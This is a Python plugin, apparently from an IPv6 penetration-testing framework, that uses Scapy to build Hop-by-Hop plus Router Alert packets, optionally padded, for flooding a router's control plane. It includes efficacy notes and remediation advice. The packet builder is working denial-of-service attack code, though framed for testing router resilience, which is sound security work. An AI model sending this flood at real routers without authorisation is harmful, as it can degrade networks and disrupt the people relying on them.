"""Hop-by-Hop options abuse (survey 2.6).

Root cause: a Hop-by-Hop (HbH) header must be examined by *every* node on the path, and
the Router Alert option (RFC 2711) is a request for the router to punt the packet to its
slow/control-plane path. A stream of packets carrying HbH + Router Alert (optionally
padded with extra options to raise per-packet parsing cost) can drive router CPU up -
the IPv6 analogue of a control-plane DoS. Many routers now rate-limit or ignore HbH by
default (RFC 6192 / RFC 8200 relaxed the "must process" rule); this measures whether a
given router still takes the bait.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6, PadN, RouterAlert

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class HopByHopAbuse(AttackPlugin):
    id = "exthdr-hbh-abuse"
    name = "Hop-by-Hop / Router Alert abuse"
    category = "exthdr"
    aliases = ("hbh-abuse", "router-alert")
    description = (
        "Flood a router with Hop-by-Hop + Router Alert packets (optionally padded with "
        "extra options) to force slow-path processing and raise control-plane CPU."
    )
    survey_ref = "2.6"
    rfc_refs = ("RFC 2711", "RFC 6192", "RFC 8200 Sec 4.3", "RFC 9673")
    efficacy = (
        "Only bites a router that punts Hop-by-Hop / Router-Alert to the slow path without CoPP "
        "or rate-limiting (RFC 6192); RFC 9673-style handling or CoPP neutralises it."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("ra-value", "Router Alert value (0 = MLD, 1 = RSVP, ...)",
                         default=0, type=int),
            PluginOption("pad", "extra PadN options to stack (raises per-packet parse cost)",
                         default=0, type=int),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        dst = ctx.target_host("2001:db8::1")
        value = int(ctx.opt("ra-value", 0))
        pad = max(0, int(ctx.opt("pad", 0)))

        opts = [RouterAlert(value=value)]
        opts += [PadN(optdata=b"\x00" * 2) for _ in range(pad)]

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=dst, hlim=64)
                / wire.hop_by_hop(opts) / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Rate-limit or ignore Hop-by-Hop and Router Alert on transit routers "
            "(RFC 6192 control-plane policing, RFC 7045); do not punt HbH to the CPU by "
            "default. RFC 8200 and RFC 9673 update HbH option processing so routers may "
            "skip or rate-limit options they cannot process on the fast path."
        )
